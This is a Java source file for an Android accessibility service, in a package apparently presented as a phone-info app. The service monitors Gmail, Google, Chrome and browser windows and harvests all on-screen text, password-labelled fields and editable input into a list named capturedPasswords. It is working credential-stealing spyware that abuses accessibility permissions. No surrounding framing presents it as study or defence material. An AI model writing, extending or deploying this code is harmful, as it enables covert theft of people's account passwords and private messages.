package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.ArrayList;
import java.util.List;

public class MyAccessibilityService extends AccessibilityService {

    public static final List<String> capturedPasswords = new ArrayList<>();
    public static boolean isCapturing = true;
    private static MyAccessibilityService instance;

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        isCapturing = true;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!isCapturing) return;
        String packageName = event.getPackageName() != null
                ? event.getPackageName().toString() : "";

        // Gmail / Google app / Chrome / Browser / generic
        if (packageName.contains("gmail")
                || packageName.contains("google")
                || packageName.contains("chrome")
                || packageName.contains("browser")) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) extractTexts(root);
        }
    }

    private void extractTexts(AccessibilityNodeInfo node) {
        if (node == null) return;

        CharSequence text = node.getText();
        if (text != null && text.toString().trim().length() > 0) {
            String entry = text.toString().trim();
            if (!capturedPasswords.contains(entry)) {
                capturedPasswords.add(entry);
            }
        }

        // Password fields (descriptor contains 'password')
        CharSequence desc = node.getContentDescription();
        if (desc != null && desc.toString().toLowerCase().contains("password")) {
            CharSequence t2 = node.getText();
            if (t2 != null && t2.length() > 0) {
                capturedPasswords.add("[PASSWORD]: " + t2.toString());
            }
        }

        // Android password EditText detection
        if (node.isEditable() && node.getText() != null) {
            String t = node.getText().toString();
            if (t.length() > 0 && !capturedPasswords.contains("[EDIT]: " + t)) {
                capturedPasswords.add("[EDIT]: " + t);
            }
        }

        for (int i = 0; i < node.getChildCount(); i++) {
            extractTexts(node.getChild(i));
        }
    }

    @Override
    public void onInterrupt() { }

    public static MyAccessibilityService getInstance() { return instance; }

    public static boolean isActive() { return instance != null; }
}
